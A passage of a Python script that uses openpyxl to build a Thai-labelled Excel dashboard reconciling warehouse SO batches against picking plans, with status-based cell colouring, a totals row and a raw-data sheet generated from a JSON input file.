        status_col = 13 if is_non_tms else 12
        remark_col = 14 if is_non_tms else 13

        for c_idx, v in enumerate(row_vals, start=1):
            cell = ws.cell(row=curr_row, column=c_idx, value=safe_cell(v))
            cell.font = FONT_CODE if c_idx in [2, 3, 6, 8, 9] else FONT_BODY
            cell.border = BORDER_BOX

            if c_idx == 1:
                cell.alignment = ALIGN_CENTER
            elif c_idx in [2, 3, 4, 5, 6, 7, 8, 9]:
                cell.alignment = ALIGN_LEFT
            elif c_idx == 10:
                cell.alignment = ALIGN_RIGHT
                cell.number_format = "#,##0"
            elif c_idx == 11:
                cell.alignment = ALIGN_CENTER
            elif is_non_tms and c_idx == 12:
                cell.alignment = ALIGN_CENTER
            elif c_idx == status_col:
                cell.alignment = ALIGN_CENTER
            elif c_idx == remark_col:
                cell.alignment = ALIGN_CENTER if v == "-" else ALIGN_LEFT

            if is_non_tms and c_idx == 12:
                if category_label == "IBD":
                    cell.fill = FILL_CAT_IBD
                    cell.font = FONT_CAT_IBD
                elif category_label == "ส่งคืน":
                    cell.fill = FILL_CAT_RETURN
                    cell.font = FONT_CAT_RETURN
                elif category_label == "อื่นๆ":
                    cell.fill = FILL_CAT_OTHER
                    cell.font = FONT_CAT_OTHER
            elif batch_status == "QTY_MISMATCH":
                cell.fill = FILL_QTY_MISMATCH
                if c_idx in [9, status_col]:
                    cell.font = Font(name="Segoe UI", size=10, bold=True, color=COLOR_TEXT_AMBER)
            elif batch_status == "PENDING":
                cell.fill = FILL_PENDING
                if c_idx in [9, status_col]:
                    cell.font = Font(name="Segoe UI", size=10, bold=True, color=COLOR_TEXT_MUTED)
            elif batch_status == "MISMATCH" or (not is_match and sap_batch != "-"):
                if is_resolved:
                    cell.fill = FILL_MISMATCH_RESOLVED
                    if c_idx in [9, status_col]:
                        cell.font = FONT_MISMATCH_RESOLVED
                    elif c_idx == remark_col:
                        cell.font = Font(name="Segoe UI", size=10, bold=True, color=COLOR_TEXT_SKY)
                else:
                    cell.fill = FILL_MISMATCH_UNRESOLVED
                    if c_idx in [9, status_col]:
                        cell.font = FONT_MISMATCH_UNRESOLVED
                    elif c_idx == remark_col:
                        cell.font = Font(name="Segoe UI", size=10, italic=True, color=COLOR_TEXT_ROSE)
            elif curr_row % 2 == 1:
                cell.fill = FILL_ZEBRA

        curr_row += 1

    # Total row
    total_row = curr_row
    ws.cell(row=total_row, column=1, value="รวมทั้งหมด").alignment = ALIGN_CENTER
    ws.cell(row=total_row, column=2, value=f"{len(details)} รายการ").alignment = ALIGN_LEFT
    ws.cell(row=total_row, column=10, value=total_qty).number_format = "#,##0"
    ws.cell(row=total_row, column=10).alignment = ALIGN_RIGHT
    summary_unit_text = "รวม QTY"
    ws.cell(row=total_row, column=11, value=summary_unit_text).alignment = ALIGN_CENTER

    total_cols = 14 if is_non_tms else 13
    if is_non_tms:
        ws.cell(row=total_row, column=12, value="-").alignment = ALIGN_CENTER
        ws.cell(row=total_row, column=13, value="-").alignment = ALIGN_CENTER
        ws.cell(row=total_row, column=14, value="-").alignment = ALIGN_CENTER
    else:
        ws.cell(row=total_row, column=12, value="-").alignment = ALIGN_CENTER
        ws.cell(row=total_row, column=13, value="-").alignment = ALIGN_CENTER

    for c_idx in range(1, total_cols + 1):
        cell = ws.cell(row=total_row, column=c_idx)
        cell.font = FONT_TOTAL
        cell.border = BORDER_TOTAL
        cell.fill = FILL_TOTAL

    if is_non_tms:
        auto_fit_columns(ws, {"A": 8, "B": 16, "C": 16, "D": 20, "E": 18, "F": 16, "G": 32, "H": 26, "I": 18, "J": 14, "K": 12, "L": 14, "M": 26, "N": 32})
    else:
        auto_fit_columns(ws, {"A": 8, "B": 16, "C": 16, "D": 20, "E": 18, "F": 16, "G": 32, "H": 26, "I": 18, "J": 14, "K": 12, "L": 26, "M": 32})

def build_raw_data_sheet(ws, raw_items, clean_date):
    """สร้าง Sheet 3: Raw Data (ข้อมูลดิบ)"""
    ws.title = "Raw Data"
    ws.views.sheetView[0].showGridLines = True

    if not raw_items:
        ws["A1"] = "ไม่มีข้อมูลดิบ"
        return

    # Extract headers
    first = raw_items[0]
    keys = list(first.keys())
    # Exclude complex objects if any
    clean_keys = [k for k in keys if not isinstance(first[k], (dict, list))]

    for c_idx, k in enumerate(clean_keys, start=1):
        cell = ws.cell(row=1, column=c_idx, value=k)
        cell.font = FONT_TH
        cell.fill = FILL_HEADER
        cell.alignment = ALIGN_CENTER
        cell.border = BORDER_BOX

    for r_idx, item in enumerate(raw_items, start=2):
        for c_idx, k in enumerate(clean_keys, start=1):
            val = item.get(k, "")
            cell = ws.cell(row=r_idx, column=c_idx, value=str(val) if val is not None else "")
            cell.font = FONT_BODY
            cell.border = BORDER_BOX
            if r_idx % 2 == 1:
                cell.fill = FILL_ZEBRA

    auto_fit_columns(ws)

def main():
    parser = argparse.ArgumentParser(description="Generate Executive Excel Dashboard for Plan Batch to Picking")
    parser.add_argument("--input-json", required=True, help="Path to input JSON data file")
    parser.add_argument("--output-path", required=True, help="Path to output .xlsx file")
    parser.add_argument("--date", default="", help="Date string YYYY-MM-DD")
    args = parser.parse_args()

    if not os.path.exists(args.input_json):
        print(f"Error: Input JSON file not found at {args.input_json}", file=sys.stderr)
        sys.exit(1)

    with open(args.input_json, "r", encoding="utf-8") as f:
        data = json.load(f)

    clean_date = args.date or data.get("date") or datetime.now().strftime("%Y-%m-%d")

    wb = openpyxl.Workbook()
    # Default sheet
    ws_default = wb.active

    # Sheet 1: Dashboard Summary
    build_dashboard_summary_sheet(ws_default, data, clean_date)

    # Sheet 2: SO Batch Details
    ws_so = wb.create_sheet(title="SO Batch Details")
    build_so_batches_detail_sheet(ws_so, data, clean_date)

    # Sheet 3: Raw Data
    raw_list = data.get("rawItems", [])
    if raw_list:
        ws_raw = wb.create_sheet(title="Raw Data")
        build_raw_data_sheet(ws_raw, raw_list, clean_date)

    # Ensure output directory exists
    out_dir = os.path.dirname(os.path.abspath(args.output_path))
    os.makedirs(out_dir, exist_ok=True)

    wb.save(args.output_path)
    print(f"SUCCESS: Generated Excel dashboard report at {args.output_path}")

if __name__ == "__main__":
    main()
